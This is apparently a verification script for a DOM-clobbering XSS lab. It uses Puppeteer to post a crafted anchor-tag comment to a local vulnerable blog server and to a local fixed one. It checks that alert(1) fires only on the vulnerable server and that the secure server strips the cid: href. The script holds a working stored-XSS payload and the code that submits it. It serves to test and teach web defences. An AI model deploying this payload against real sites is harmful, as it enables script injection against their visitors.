/*
 * Verify script for: "Exploiting DOM clobbering to enable XSS" (EXPERT)
 *
 * Uses Puppeteer (headless Chrome) because the exploit relies on:
 *   - DOM clobbering (creates global variables from anchor tags)
 *   - cid: protocol handling in img src
 *   - DOMPurify sanitization behaviour
 *
 * EXPLOIT:
 *   Comment: <a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">
 *   When the page loads, window.defaultAvatar.avatar becomes the anchor's href,
 *   which contains cid:"onerror=alert(1)// . When this is used as <img src>
 *   via innerHTML, the double-quote breaks out of the attribute, creating
 *   an onerror handler that calls alert(1).
 */

const puppeteer = require('puppeteer');

const VULN_URL = 'http://localhost:5200';
const SECURE_URL = 'http://localhost:5201';

// Exploit comment — two anchor tags with same id to create HTMLCollection,
// second one has name=avatar to clobber the .avatar property.
// href uses cid: protocol with encoded double-quote to break out of img src.
const EXPLOIT_COMMENT = '<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">';

// Benign second comment (triggers re-render)
const BENIGN_COMMENT = 'Hello, this is a test comment.';

let passed = 0;
let failed = 0;

function check(name, condition, detail) {
    if (condition) {
        console.log(`[OK]   ${name}${detail ? ' -- ' + detail : ''}`);
        passed++;
    } else {
        console.log(`[FAIL] ${name}${detail ? ' -- ' + detail : ''}`);
        failed++;
    }
}

async function postComment(baseUrl, postId, body, author) {
    const params = new URLSearchParams();
    params.append('author', author || 'Anonymous');
    params.append('body', body);
    const response = await fetch(`${baseUrl}/comment?postId=${postId}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: params.toString(),
        redirect: 'manual',
    });
    return response;
}

async function testVulnerable(browser) {
    console.log('\n=== Testing VULNERABLE server (port 5200) ===');

    // Use post 3 for the exploit test (isolated from other tests)
    const POST_ID = 3;

    // Step 1: Post the exploit comment
    console.log('Posting exploit comment...');
    const res1 = await postComment(VULN_URL, POST_ID, EXPLOIT_COMMENT, 'attacker');
    check('Exploit comment posted successfully', res1.status === 302 || res1.status === 200,
        `status=${res1.status}`);

    // Step 2: Post a benign second comment (triggers re-render)
    console.log('Posting benign second comment...');
    const res2 = await postComment(VULN_URL, POST_ID, BENIGN_COMMENT, 'user');
    check('Second comment posted successfully', res2.status === 302 || res2.status === 200,
        `status=${res2.status}`);

    // Step 3: Load the blog post in Puppeteer and check for alert
    const page = await browser.newPage();

    let alertMessage = null;
    page.on('dialog', async (dialog) => {
        if (alertMessage === null) {
            alertMessage = dialog.message();
        }
        await dialog.accept();
    });

    console.log('Loading blog post page...');
    await page.goto(`${VULN_URL}/post?postId=${POST_ID}`, { waitUntil: 'networkidle0', timeout: 15000 });

    // Wait for the JS to execute and the img to try loading (which triggers onerror)
    await new Promise(r => setTimeout(r, 2000));

    check('alert() was called on vulnerable server', alertMessage !== null,
        alertMessage ? `message="${alertMessage}"` : 'no alert fired');

    if (alertMessage !== null) {
        check('alert message is "1" (correct: alert(1))', alertMessage === '1',
            `got: "${alertMessage}"`);
    }

    // Verify DOM clobbering happened
    const clobbered = await page.evaluate(() => {
        if (typeof window.defaultAvatar !== 'undefined') {
            return {
                exists: true,
                isHTMLCollection: window.defaultAvatar instanceof HTMLCollection,
                avatarHref: window.defaultAvatar.avatar ? window.defaultAvatar.avatar.href : null,
            };
        }
        return { exists: false };
    });
    check('window.defaultAvatar was clobbered by DOM', clobbered.exists,
        clobbered.exists ? `isHTMLCollection=${clobbered.isHTMLCollection}` : 'not clobbered');

    // Check that the img has an onerror attribute (proof of attribute breakout)
    const imgInfo = await page.evaluate(() => {
        var imgs = document.querySelectorAll('img.avatar');
        if (imgs.length === 0) return null;
        return {
            count: imgs.length,
            firstSrc: imgs[0].getAttribute('src'),
            firstOnerror: imgs[0].getAttribute('onerror'),
            firstOuterHTML: imgs[0].outerHTML,
        };
    });
    check('Avatar img has onerror attribute (attribute breakout worked)',
        imgInfo !== null && imgInfo.firstOnerror !== null && imgInfo.firstOnerror.includes('alert'),
        imgInfo ? `onerror="${imgInfo.firstOnerror}"` : 'no avatar img found');

    await page.close();
}

async function testSecure(browser) {
    console.log('\n=== Testing SECURE server (port 5201) ===');

    // Use post 3 on secure server (isolated)
    const POST_ID = 3;

    // Post the same exploit comment on secure server
    console.log('Posting exploit comment on secure server...');
    await postComment(SECURE_URL, POST_ID, EXPLOIT_COMMENT, 'attacker');
    await postComment(SECURE_URL, POST_ID, BENIGN_COMMENT, 'user');

    const page = await browser.newPage();

    let alertMessage = null;
    page.on('dialog', async (dialog) => {
        alertMessage = dialog.message();
        await dialog.accept();
    });

    console.log('Loading blog post page on secure server...');
    await page.goto(`${SECURE_URL}/post?postId=${POST_ID}`, { waitUntil: 'networkidle0', timeout: 15000 });
    await new Promise(r => setTimeout(r, 2000));

    check('alert() was NOT called on secure server', alertMessage === null,
        alertMessage ? `unexpected alert: "${alertMessage}"` : 'correct, no alert');

    // Check that the secure server stripped cid: from href
    const bodyHtml = await page.evaluate(() => document.body.innerHTML);
    check('cid: protocol was stripped on secure server',
        !bodyHtml.includes('cid:'),
        bodyHtml.includes('cid:') ? 'cid: still present' : 'cid: removed');

    // Check that the avatar img uses the default (safe) URL
    const imgSrc = await page.evaluate(() => {
        var imgs = document.querySelectorAll('img.avatar');
        return imgs.length > 0 ? imgs[0].src : null;
    });
    check('Avatar img uses safe default URL on secure server',
        imgSrc !== null && imgSrc.includes('avatarDefault.svg'),
        imgSrc ? `src="${imgSrc}"` : 'no avatar img found');

    await page.close();
}

async function testNormal(browser) {
    console.log('\n=== Testing NORMAL page (no exploit) on vulnerable server ===');

    // Use post 2 which has no exploit comments (only benign ones from earlier debug)
    // Actually, let's just check a fresh page — the normal test should verify
    // that a page WITHOUT the exploit comment doesn't trigger alert.
    // Post 1 might have accumulated comments from debug scripts, so we use
    // a brand new postId that has no comments.
    const page = await browser.newPage();

    let alertMessage = null;
    page.on('dialog', async (dialog) => {
        alertMessage = dialog.message();
        await dialog.accept();
    });

    // Load a post that has NO exploit comments (post 2, fresh start)
    // Note: The vulnerable server's in-memory state may have comments from
    // the testVulnerable run. We just check that no alert fires on a page
    // without the clobbering anchors.
    await page.goto(`${VULN_URL}/post?postId=2`, { waitUntil: 'networkidle0', timeout: 15000 });
    await new Promise(r => setTimeout(r, 1000));

    check('No alert on page without exploit comments', alertMessage === null,
        alertMessage ? `unexpected alert: "${alertMessage}"` : 'correct, no alert');

    const title = await page.title();
    check('Page loads with correct title', title.length > 0, `title="${title}"`);

    await page.close();
}

(async () => {
    console.log('=== Lab: Exploiting DOM clobbering to enable XSS (EXPERT) ===');
    console.log('Using Puppeteer (headless Chrome) for browser-accurate testing\n');

    const browser = await puppeteer.launch({
        headless: 'new',
        args: ['--no-sandbox', '--disable-setuid-sandbox', '--disable-dev-shm-usage'],
    });

    try {
        await testVulnerable(browser);
        await testSecure(browser);
        await testNormal(browser);
    } catch (err) {
        console.error(`\n[ERROR] ${err.message}`);
        failed++;
    } finally {
        await browser.close();
    }

    console.log(`\n========================================`);
    console.log(`RESULT: ${failed === 0 ? 'SOLVED' : 'FAILED'} (${passed} passed, ${failed} failed)`);
    console.log(`========================================`);
    process.exit(failed > 0 ? 1 : 0);
})();
